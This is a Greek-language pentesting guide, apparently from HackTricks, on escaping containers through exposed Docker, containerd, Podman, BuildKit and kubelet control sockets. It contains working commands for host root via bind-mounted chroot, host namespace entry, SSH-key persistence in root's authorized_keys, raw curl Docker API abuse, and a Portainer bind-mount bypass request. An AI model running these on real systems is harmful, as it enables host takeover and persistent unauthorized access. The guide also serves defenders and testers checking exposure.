# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Έκθεση API Runtime και Daemon

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Επισκόπηση

Πολλές πραγματικές παραβιάσεις κοντέινερ δεν ξεκινούν καθόλου με διαφυγή από namespace. Ξεκινούν με πρόσβαση στο επίπεδο ελέγχου του runtime. Αν ένας φόρτος εργασίας μπορεί να επικοινωνήσει με το `dockerd`, το `containerd`, το CRI-O, το Podman ή το kubelet μέσω ενός προσαρτημένου socket Unix ή ενός εκτεθειμένου ακροατή TCP, ο εισβολέας ενδέχεται να μπορεί να ζητήσει τη δημιουργία ενός νέου κοντέινερ με περισσότερα προνόμια, να προσαρτήσει το σύστημα αρχείων του host, να ενταχθεί στα namespaces του host ή να ανακτήσει ευαίσθητες πληροφορίες του κόμβου. Σε αυτές τις περιπτώσεις, το API του runtime αποτελεί το πραγματικό όριο ασφαλείας και η παραβίασή του ισοδυναμεί ουσιαστικά με παραβίαση του host.

Γι’ αυτό η έκθεση των socket του runtime θα πρέπει να τεκμηριώνεται χωριστά από τις προστασίες του πυρήνα. Ένα κοντέινερ με συνήθεις περιορισμούς seccomp, capabilities και MAC μπορεί και πάλι να απέχει μόλις μία κλήση API από την παραβίαση του host, αν έχει προσαρτημένο στο εσωτερικό του το `/var/run/docker.sock` ή το `/run/containerd/containerd.sock`. Η απομόνωση του τρέχοντος κοντέινερ από τον πυρήνα μπορεί να λειτουργεί ακριβώς όπως έχει σχεδιαστεί, ενώ το επίπεδο διαχείρισης του runtime παραμένει πλήρως εκτεθειμένο.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Μοντέλα πρόσβασης σε Daemon

Το Docker Engine εκθέτει παραδοσιακά το προνομιούχο API του μέσω του τοπικού socket Unix στη διεύθυνση `unix:///var/run/docker.sock`. Ιστορικά, έχει επίσης εκτεθεί απομακρυσμένα μέσω ακροατών TCP, όπως το `tcp://0.0.0.0:2375` ή ένας ακροατής με προστασία TLS στη θύρα `2376`. Η απομακρυσμένη έκθεση του daemon χωρίς ισχυρό TLS και έλεγχο ταυτότητας πελάτη ουσιαστικά μετατρέπει το Docker API σε απομακρυσμένη διεπαφή root.

Τα containerd, CRI-O, Podman και kubelet εκθέτουν αντίστοιχες επιφάνειες υψηλού αντίκτυπου. Οι ονομασίες και οι ροές εργασίας διαφέρουν, αλλά η λογική παραμένει ίδια. Αν η διεπαφή επιτρέπει στον καλούντα να δημιουργεί φόρτους εργασίας, να προσαρτά διαδρομές του host, να ανακτά διαπιστευτήρια ή να τροποποιεί κοντέινερ που εκτελούνται, τότε αποτελεί προνομιούχο κανάλι διαχείρισης και πρέπει να αντιμετωπίζεται ανάλογα.

Μια διαδικτυακή διεπαφή διαχείρισης κοντέινερ μπορεί να εκθέσει το ίδιο όριο χωρίς να παρέχει στον τοπικό λογαριασμό άμεση πρόσβαση στο socket. Για παράδειγμα, το [ζήτημα #493 του Portainer](https://github.com/portainer/portainer/issues/493) κατέγραψε επαναφορά κωδικού πρόσβασης διαχειριστή χωρίς έλεγχο ταυτότητας σε μια παλαιότερη έκδοση 1.11.1. Αντιμετωπίστε μια διεπαφή χρήστη που είναι προσβάσιμη τοπικά μόνο ως ένα στοιχείο προς διερεύνηση: επιβεβαιώστε την εγκατεστημένη έκδοση και τη συμπεριφορά ελέγχου ταυτότητας, τα πραγματικά δικαιώματα διαχειριστή και κατά πόσο το διαχειριζόμενο τελικό σημείο της μπορεί να δημιουργήσει κοντέινερ με εγγράψιμη σύνδεση bind του host. Το [Portainer τεκμηριώνει](https://docs.portainer.io/admin/environments/add/docker/socket) ότι η διαχείριση μέσω socket απαιτεί πρόσβαση στο socket του Docker· ένα rootless ή περιορισμένο τελικό σημείο μειώνει τον αντίκτυπο στον host. Μην συμπεραίνετε ότι υπάρχει αδυναμία ελέγχου ταυτότητας ή πρόσβαση root στον host μόνο από το όνομα μιας διεργασίας, μια θύρα ή μια συμβολοσειρά έκδοσης.

Συνήθεις τοπικές διαδρομές που αξίζει να ελέγξετε:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Παλαιότερες ή πιο εξειδικευμένες στοίβες μπορεί επίσης να εκθέτουν τελικά σημεία όπως τα `dockershim.sock`, `frakti.sock` ή `rktlet.sock`. Αυτά είναι λιγότερο συνηθισμένα σε σύγχρονα περιβάλλοντα, αλλά όταν τα συναντάτε, πρέπει να τα αντιμετωπίζετε με την ίδια προσοχή, καθώς αντιπροσωπεύουν επιφάνειες ελέγχου του runtime και όχι συνηθισμένα socket εφαρμογών.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Επικυρώστε ισοδύναμες μορφές προσάρτησης του Docker API στον διακομιστή μεσολάβησης διαχείρισης

Ένα περιβάλλον διαχείρισης μπορεί να επιτρέπει τη δημιουργία κοντέινερ, ενώ απαγορεύει τις προσαρτήσεις bind του κεντρικού συστήματος. Τόσο οι συμβολοσειρές `HostConfig.Binds` όσο και τα αντικείμενα `HostConfig.Mounts` μπορούν να ζητήσουν προσαρτήσεις bind μέσω του Docker API. Ένας διακομιστής μεσολάβησης Portainer για τη δημιουργία κοντέινερ έλεγχε το `Binds`, αλλά παρέβλεπε τις εγγραφές `Mounts` με `Type: "bind"`. Ένας πιστοποιημένος χρήστης χωρίς δικαιώματα διαχειριστή, με δικαίωμα δημιουργίας κοντέινερ, μπορούσε να χρησιμοποιήσει το εναλλακτικό πεδίο παρά τον περιορισμό στις προσαρτήσεις bind.<sup>[[3]](#references)[[4]](#references)</sup> Το σχετικό απόσπασμα του σώματος του αιτήματος είναι:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Αν ο ευάλωτος διακομιστής μεσολάβησης αποδεχτεί το αίτημα, ο δαίμονας προσαρτά την πηγή με τα δικά του προνόμια· μια προσαρμογή με δικαιώματα ανάγνωσης και εγγραφής μπορεί να εκθέσει αρχεία του κεντρικού συστήματος στο κοντέινερ. Πρόκειται για κενό εξουσιοδότησης στον διακομιστή μεσολάβησης, όχι για μη πιστοποιημένη πρόσβαση στον δαίμονα του Docker. Κατά την αξιολόγηση του περιορισμού προσαρτήσεων bind του διακομιστή μεσολάβησης, ελέγξτε και τις δύο μορφές API.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Ασφαλής απομακρυσμένη πρόσβαση

Αν ένας δαίμονας πρέπει να είναι προσβάσιμος πέρα από το τοπικό socket, η σύνδεση πρέπει να προστατεύεται με TLS και, κατά προτίμηση, με αμοιβαία πιστοποίηση, ώστε ο δαίμονας να επαληθεύει τον πελάτη και ο πελάτης τον δαίμονα. Η παλιά συνήθεια να ανοίγεται ο δαίμονας του Docker μέσω απλού HTTP για λόγους ευκολίας είναι ένα από τα πιο επικίνδυνα λάθη στη διαχείριση κοντέινερ, επειδή η επιφάνεια του API αρκεί για την απευθείας δημιουργία προνομιούχων κοντέινερ.

Το ιστορικό μοτίβο ρύθμισης παραμέτρων του Docker έμοιαζε ως εξής:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Σε συστήματα με βάση το systemd, η επικοινωνία με τον δαίμονα μπορεί επίσης να εμφανίζεται ως `fd://`, που σημαίνει ότι η διεργασία κληρονομεί ένα ήδη ανοιχτό socket από το systemd, αντί να το δεσμεύει απευθείας η ίδια. Το σημαντικό δίδαγμα δεν αφορά την ακριβή σύνταξη, αλλά τις συνέπειες για την ασφάλεια. Μόλις ο δαίμονας αρχίσει να ακούει πέρα από ένα τοπικό socket με αυστηρά ελεγχόμενα δικαιώματα, η ασφάλεια μεταφοράς και η πιστοποίηση του πελάτη γίνονται υποχρεωτικές και όχι προαιρετικά μέτρα ενίσχυσης της ασφάλειας.

## <span class="translation-source-anchor" id="abuse"></span>Κατάχρηση

Αν υπάρχει socket περιβάλλοντος εκτέλεσης, επιβεβαιώστε ποιο είναι, αν υπάρχει συμβατός πελάτης και αν είναι δυνατή η πρόσβαση μέσω απλού HTTP ή gRPC:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Αυτές οι εντολές είναι χρήσιμες, επειδή διακρίνουν μια ανενεργή διαδρομή από ένα προσαρτημένο αλλά μη προσβάσιμο socket και από ένα ενεργό API με προνόμια. Αν ο πελάτης λειτουργήσει, το επόμενο ερώτημα είναι αν το API μπορεί να εκκινήσει νέο κοντέινερ με προσαρτήσεις bind του κεντρικού συστήματος ή κοινή χρήση χώρων ονομάτων του κεντρικού συστήματος.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Όταν δεν είναι εγκατεστημένος πελάτης

Η απουσία των `docker`, `podman` ή άλλου εύχρηστου CLI δεν σημαίνει ότι το socket είναι ασφαλές. Το Docker Engine επικοινωνεί μέσω HTTP πάνω από το Unix socket, ενώ το Podman διαθέτει τόσο API συμβατό με το Docker όσο και εγγενές API Libpod μέσω του `podman system service`. Αυτό σημαίνει ότι ακόμη και ένα στοιχειώδες περιβάλλον με μόνο το `curl` μπορεί να αρκεί για τον χειρισμό του δαίμονα:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Για εκτέλεση κώδικα PHP με περιορισμό μέσω του `open_basedir`, οι [συνδέσεις Unix socket αποτελούν ξεχωριστή οδό](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), όταν η διεργασία PHP έχει δικαίωμα σε επίπεδο λειτουργικού συστήματος να συνδεθεί.

Αυτό έχει σημασία κατά την εκμετάλλευση μετά την παραβίαση, επειδή οι αμυνόμενοι μερικές φορές αφαιρούν τα συνηθισμένα εκτελέσιμα αρχεία πελάτη, αλλά αφήνουν προσαρτημένο το socket διαχείρισης. Σε κεντρικά συστήματα Podman, να θυμάστε ότι η διαδρομή υψηλής αξίας διαφέρει μεταξύ rootful και rootless εγκαταστάσεων: `unix:///run/podman/podman.sock` για υπηρεσίες rootful και `unix://$XDG_RUNTIME_DIR/podman/podman.sock` για rootless.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Πλήρες παράδειγμα: από το Docker socket σε πρόσβαση root στον host

Αν είναι προσβάσιμο το `docker.sock`, η κλασική μέθοδος διαφυγής είναι να ξεκινήσει ένα νέο container που προσαρτά το ριζικό σύστημα αρχείων του host και έπειτα να εκτελεστεί `chroot` σε αυτό:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Έτσι αποκτάται άμεση δυνατότητα εκτέλεσης ως root στον host μέσω του δαίμονα Docker. Οι επιπτώσεις δεν περιορίζονται στην ανάγνωση αρχείων. Μόλις εισέλθει στο νέο container, ο εισβολέας μπορεί να τροποποιήσει αρχεία του host, να συλλέξει διαπιστευτήρια, να εγκαταστήσει μηχανισμούς διατήρησης πρόσβασης ή να ξεκινήσει πρόσθετα προνομιούχα workloads.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Πλήρες παράδειγμα: από το Docker socket στα namespaces του host

Αν ο εισβολέας προτιμά την είσοδο σε namespace αντί για πρόσβαση μόνο στο σύστημα αρχείων:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Με αυτή τη μέθοδο αποκτάται πρόσβαση στον host ζητώντας από το runtime να δημιουργήσει νέο container με ρητή έκθεση των namespaces του host, αντί να γίνει εκμετάλλευση του υπάρχοντος container.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Μοτίβο διατήρησης πρόσβασης μέσω Docker socket

Ο έλεγχος του runtime μπορεί επίσης να αξιοποιηθεί για διατήρηση πρόσβασης, αντί για μια εφάπαξ πρόσβαση μέσω shell. Το γενικό μοτίβο είναι η δημιουργία ενός βοηθητικού container με προσάρτηση του host, η εγγραφή εξουσιοδοτημένου υλικού πρόσβασης ή ενός hook εκκίνησης στο προσαρτημένο σύστημα αρχείων του host και, στη συνέχεια, η επαλήθευση ότι ο host το χρησιμοποιεί.

Ενδεικτική μορφή:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Η ίδια ιδέα μπορεί να εφαρμοστεί σε μονάδες systemd, τμήματα cron, αρχεία εκκίνησης εφαρμογών ή κλειδιά SSH, ανάλογα με το τι θέλει να αποδείξει ο χειριστής. Το σημαντικό είναι ότι η μόνιμη αλλαγή γίνεται μέσω της εξουσίας του δαίμονα runtime στο σύστημα αρχείων του host, όχι μέσω πρόσθετων δικαιωμάτων στο αρχικό container.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Μετάβαση μέσω βοηθητικού εργαλείου στο ακατέργαστο Docker API

Όταν λείπει το Docker CLI, η ίδια ροή με βοηθητικό container και προσάρτηση του host μπορεί να υλοποιηθεί μέσω HTTP πάνω από το Unix socket. Η γενική ροή είναι: επιβεβαίωση του API, δημιουργία βοηθητικού container με bind mount του host, εκκίνησή του, δημιουργία μιας instance εκτέλεσης και εκκίνηση αυτής της εκτέλεσης.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Το τελικό αίτημα `/exec/<id>/start` εξαρτάται από το exec ID που επιστρέφεται, αλλά το ζήτημα ασφάλειας δεν εξαρτάται από τις ακριβείς λεπτομέρειες του JSON: η ακατέργαστη πρόσβαση σε API ενός δαίμονα Docker που εκτελείται ως root αρκεί για να ζητηθεί ένα ισχυρότερο βοηθητικό workload.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Πλήρες παράδειγμα: socket containerd

Ένα προσαρτημένο socket `containerd` είναι συνήθως εξίσου επικίνδυνο:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Αν υπάρχει διαθέσιμο ένα πρόγραμμα-πελάτης που μοιάζει περισσότερο με το Docker, το `nerdctl` μπορεί να είναι πιο βολικό από το `ctr`, επειδή διαθέτει γνώριμες σημαίες όπως οι `--privileged`, `--pid=host` και `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Η επίπτωση είναι και πάλι η παραβίαση του host. Ακόμη κι αν απουσιάζουν τα ειδικά εργαλεία του Docker, ένα άλλο API runtime μπορεί να παρέχει την ίδια διοικητική ισχύ. Σε κόμβους Kubernetes, το `crictl` μπορεί επίσης να αρκεί για αναγνώριση και αλληλεπίδραση με containers, επειδή επικοινωνεί απευθείας με το endpoint CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket BuildKit

Το `buildkitd` είναι εύκολο να παραβλεφθεί, επειδή πολλοί το θεωρούν «απλώς το backend της διαδικασίας build», αλλά ο δαίμονας εξακολουθεί να αποτελεί προνομιούχο επίπεδο ελέγχου. Ένα προσβάσιμο `buildkitd.sock` μπορεί να επιτρέψει σε έναν εισβολέα να εκτελέσει αυθαίρετα βήματα build, να επιθεωρήσει τις δυνατότητες των workers και να χρησιμοποιήσει τοπικά contexts από το παραβιασμένο περιβάλλον, καθώς και να ζητήσει επικίνδυνα entitlements όπως τα `network.host` ή `security.insecure`, όταν ο δαίμονας έχει ρυθμιστεί ώστε να τα επιτρέπει.

Χρήσιμες πρώτες αλληλεπιδράσεις είναι:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Αν ο δαίμονας δέχεται αιτήματα build, ελέγξτε αν είναι διαθέσιμα τα μη ασφαλή entitlements:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Οι ακριβείς επιπτώσεις εξαρτώνται από τη διαμόρφωση του δαίμονα, αλλά μια υπηρεσία BuildKit που εκτελείται ως root και επιτρέπει ευρεία entitlements δεν είναι μια ακίνδυνη διευκόλυνση για προγραμματιστές. Αντιμετωπίστε την ως άλλη μία ιδιαίτερα πολύτιμη επιφάνεια διαχείρισης, ειδικά σε runners CI και κοινόχρηστους κόμβους build.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet API μέσω TCP

Το kubelet δεν είναι runtime κοντέινερ, αλλά εξακολουθεί να αποτελεί μέρος του επιπέδου διαχείρισης κόμβων και συχνά περιλαμβάνεται στη συζήτηση για τα όρια εμπιστοσύνης. Αν η ασφαλής θύρα του kubelet `10250` είναι προσβάσιμη από το workload ή αν εκτεθούν διαπιστευτήρια κόμβου, kubeconfigs ή δικαιώματα διακομιστή μεσολάβησης, ο εισβολέας ενδέχεται να μπορεί να απαριθμήσει Pods, να ανακτήσει αρχεία καταγραφής, ή να εκτελέσει εντολές σε κοντέινερ τοπικά στον κόμβο, χωρίς να περάσει ποτέ από τη διαδρομή admission του διακομιστή API του Kubernetes.

Ξεκινήστε με απλή ανακάλυψη:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Αν η διαδρομή μέσω του kubelet ή του διακομιστή μεσολάβησης του API server επιτρέπει `exec`, ένας πελάτης με υποστήριξη WebSocket μπορεί να το αξιοποιήσει για την εκτέλεση κώδικα σε άλλα κοντέινερ του κόμβου. Γι’ αυτό και το `nodes/proxy` με μόνο δικαίωμα `get` είναι πιο επικίνδυνο απ’ όσο ακούγεται: το αίτημα μπορεί και πάλι να φτάσει σε endpoints του kubelet που εκτελούν εντολές, ενώ αυτές οι άμεσες αλληλεπιδράσεις με το kubelet δεν εμφανίζονται στα συνήθη αρχεία καταγραφής ελέγχου του Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Έλεγχοι

Σκοπός αυτών των ελέγχων είναι να διαπιστωθεί αν το κοντέινερ μπορεί να αποκτήσει πρόσβαση σε οποιοδήποτε επίπεδο διαχείρισης που θα έπρεπε να βρίσκεται εκτός του ορίου εμπιστοσύνης.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Τι έχει ενδιαφέρον εδώ:

- Ένα προσαρτημένο socket runtime αποτελεί συνήθως άμεσο μέσο διαχειριστικής πρόσβασης και όχι απλή αποκάλυψη πληροφοριών.
- Ένας ακροατής TCP στη θύρα `2375` χωρίς TLS θα πρέπει να αντιμετωπίζεται ως συνθήκη απομακρυσμένης παραβίασης.
- Οι μεταβλητές περιβάλλοντος όπως η `DOCKER_HOST` συχνά αποκαλύπτουν ότι το workload σχεδιάστηκε σκόπιμα ώστε να επικοινωνεί με το runtime του host.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Προεπιλεγμένες ρυθμίσεις χρόνου εκτέλεσης

| Χρόνος εκτέλεσης / πλατφόρμα | Προεπιλεγμένη κατάσταση | Προεπιλεγμένη συμπεριφορά | Συνήθεις χειροκίνητες αποδυναμώσεις |
| --- | --- | --- | --- |
| Docker Engine | Τοπικό Unix socket από προεπιλογή | Το `dockerd` ακούει στο τοπικό socket και ο daemon συνήθως εκτελείται με δικαιώματα root | προσάρτηση του `/var/run/docker.sock`, έκθεση του `tcp://...:2375`, αδύναμο ή ανύπαρκτο TLS στη θύρα `2376` |
| Podman | CLI χωρίς daemon από προεπιλογή | Δεν απαιτείται δαίμονας με αυξημένα δικαιώματα που εκτελείται διαρκώς για τη συνήθη τοπική χρήση· τα API sockets ενδέχεται να είναι ακόμη διαθέσιμα όταν είναι ενεργοποιημένο το `podman system service` | έκθεση του `podman.sock`, ευρεία εκτέλεση της υπηρεσίας, χρήση API με δικαιώματα root |
| containerd | Τοπικό socket με αυξημένα δικαιώματα | Διαχειριστικό API που εκτίθεται μέσω του τοπικού socket και χρησιμοποιείται συνήθως από εργαλεία υψηλότερου επιπέδου | προσάρτηση του `containerd.sock`, ευρεία πρόσβαση μέσω `ctr` ή `nerdctl`, έκθεση namespaces με αυξημένα δικαιώματα |
| CRI-O | Τοπικό socket με αυξημένα δικαιώματα | Το endpoint CRI προορίζεται για έμπιστα στοιχεία που εκτελούνται τοπικά στον κόμβο | προσάρτηση του `crio.sock`, έκθεση του endpoint CRI σε μη έμπιστα workloads |
| kubelet του Kubernetes | API διαχείρισης τοπικό στον κόμβο | Το kubelet δεν θα πρέπει να είναι ευρέως προσβάσιμο από τα Pods· η πρόσβαση ενδέχεται να αποκαλύψει την κατάσταση των pods, διαπιστευτήρια και δυνατότητες εκτέλεσης, ανάλογα με τον έλεγχο ταυτότητας και εξουσιοδότησης | προσάρτηση sockets ή πιστοποιητικών του kubelet, αδύναμος έλεγχος ταυτότητας kubelet, δικτύωση host σε συνδυασμό με προσβάσιμο endpoint kubelet |



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [εκμετάλλευση socket του containerd, μέρος 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Κίνδυνοι παράκαμψης του API Server του Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Ενημερωτικό δελτίο ασφαλείας Portainer - Παράκαμψη περιορισμών bind-mount μέσω HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Ασφάλεια εικονικοποίησης: Περιστατικά ransomware σε ESXi και Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
